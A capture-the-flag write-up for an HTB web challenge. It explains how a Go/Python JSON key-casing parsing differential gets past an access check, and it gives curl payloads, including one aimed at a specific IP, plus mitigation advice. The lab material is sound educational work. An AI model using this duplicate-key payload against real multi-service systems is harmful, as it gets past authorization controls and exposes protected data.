# HTB Space Explorer — Writeup

**Challenge:** Web — Space Explorer  


---

## 1. Challenge Overview

Two services inside a single Docker container:

| Service   | Language | Port  | Exposure     |
|-----------|----------|-------|--------------|
| Frontend  | Go       | 8080  | Public       |
| Backend   | Python   | 8081  | Internal only |

Only port 8080 is exposed. The Python service (port 8081) is only reachable from localhost.

---

## 2. Source Code Analysis

### 2.1 Files

![Challenge source files](1.png)

- `Dockerfile` — builds Go binary + Python image, sets `FLAG` env var
- `entrypoint.sh` — starts Go on 8080, Python on 127.0.0.1:8081
- `go-app/main.go` — Go frontend
- `python-service/app.py` — Python backend with the flag

### 2.2 Go Application — `executeHandler`

![Go executeHandler](2.png)

```go
func executeHandler(w http.ResponseWriter, r *http.Request) {
    body, _ := io.ReadAll(r.Body)

    var requestData RequestData
    json.Unmarshal(body, &requestData)

    switch requestData.Action {
    case "getcosmic":
        // PROXIES the raw body to Python
        resp, _ := http.Post("http://localhost:8081/execute",
            "application/json", bytes.NewBuffer(body))
        io.Copy(w, resp.Body)

    case "getSecureCode":
        w.Write([]byte("Access denied: Invalid security clearance"))

    default:
        http.Error(w, "Invalid command", http.StatusBadRequest)
    }
}
```

Struct:

```go
type RequestData struct {
    Action string `json:"action"`
}
```

### 2.3 Python Application

![Python execute() function](3.png)

```python
@app.route('/execute', methods=['POST'])
def execute():
    data = request.get_json()

    if data['action'] == "getcosmic":
        return jsonify(random.choice(COSMIC_ANOMALIES))
    elif data['action'] == "getSecureCode":
        return jsonify({
            "flag": os.getenv("FLAG", "HTB{flag_not_set}"),
            "name": "Captain's Log",
            ...
        })
```

---

## 3. Identifying the Vulnerability

### The Problem

We need:
- **Go** to see `action = "getcosmic"` → forwards to Python
- **Python** to see `action = "getSecureCode"` → returns the flag

Same JSON body, two parsers, different results.

### The Parsing Differential

| Behavior | Go `json.Unmarshal` | Python `json.loads` / Flask |
|---|---|---|
| Key matching | **Case-insensitive** for struct fields | **Case-sensitive** dict keys |
| Duplicate keys | **Last value wins** | **Last value wins** |

In Go, `"action"`, `"Action"`, `"ACTION"` all map to the **same** `Action` struct field — last one in document order overwrites.

In Python, `data['action']` and `data['Action']` are **different dictionary keys**. Python checks specifically `data['action']` (lowercase).

### Proof — Go parsing test

```go
// Test 3: {"Action":"getSecureCode","action":"getcosmic"}
//   → Go Action = "getcosmic" (last match overwrites)

// Test 5: {"ACTION":"getSecureCode","action":"getcosmic","Action":"getcosmic"}
//   → Go Action = "getcosmic" (last match wins)
```

### The Payload

```json
{"action": "getSecureCode", "ACTION": "getcosmic"}
```

**Go's processing:**
1. `"action"` → exact match on tag → `Action = "getSecureCode"`
2. `"ACTION"` → no exact match → case-insensitive match → `Action = "getcosmic"` (overwrites!)
3. **Final:** `Action = "getcosmic"` → **passes switch, forwards to Python**

**Python's processing:**
1. `data['action']` = `"getSecureCode"`
2. `data['ACTION']` = `"getcosmic"` (different key, not checked)
3. Checks `data['action'] == "getSecureCode"` → **True! Returns flag**

---

## 4. Exploitation

### Test — Go blocks direct access

```bash
curl -s -X POST http://<target>:31787/execute \
  -H "Content-Type: application/json" \
  -d '{"action":"getSecureCode"}'
# Output: Access denied: Invalid security clearance
```

### Test — Go proxies getcosmic normally

```bash
curl -s -X POST http://<target>:31787/execute \
  -H "Content-Type: application/json" \
  -d '{"action":"getcosmic"}'
# Output: {"name":"Dark Matter Veil","src":"https://..."}
```

### Exploit — Parsing differential

```bash
curl -s -X POST http://154.57.164.74:31787/execute \
  -H "Content-Type: application/json" \
  -d '{"action":"getSecureCode","ACTION":"getcosmic"}'
```

### Flag

```json
{"flag":"-","name":"Captain's Log","src":"https://..."}
```

![Flag response](4.png)

---

## Mitigation

1. Use strict key matching in Go — reject unexpected key casings
2. Don't forward raw request bodies between services; reconstruct the request
3. Normalize the `action` field to a canonical casing before processing
